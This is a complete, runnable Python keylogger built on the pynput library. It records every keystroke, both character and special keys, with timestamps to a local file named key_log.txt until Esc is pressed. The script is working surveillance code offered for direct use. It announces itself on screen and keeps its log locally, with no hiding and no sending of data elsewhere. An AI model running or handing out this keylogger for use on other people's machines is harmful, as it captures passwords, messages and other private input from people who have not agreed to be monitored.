from pynput.keyboard import Key, Listener
import logging

# Set up logging configuration
# It will create a file named 'key_log.txt' in the same directory
logging.basicConfig(
    filename="key_log.txt",
    level=logging.DEBUG,
    format='%(asctime)s - %(message)s'
)

def on_press(key):
    try:
        # Log alphanumeric keys
        logging.info(f'Key pressed: {key.char}')
    except AttributeError:
        # Log special keys (e.g., Space, Enter, Shift)
        logging.info(f'Special key pressed: {key}')

def on_release(key):
    # Stop the keylogger if the 'Esc' key is pressed
    if key == Key.esc:
        print("\n[*] Escape key pressed. Stopping keylogger...")
        return False

if __name__ == "__main__":
    print("[*] Keylogger started.")
    print("[*] All keystrokes are being recorded in 'key_log.txt'.")
    print("[*] Press 'Esc' to stop the capture.")
    
    # Start listening to keystrokes
    with Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()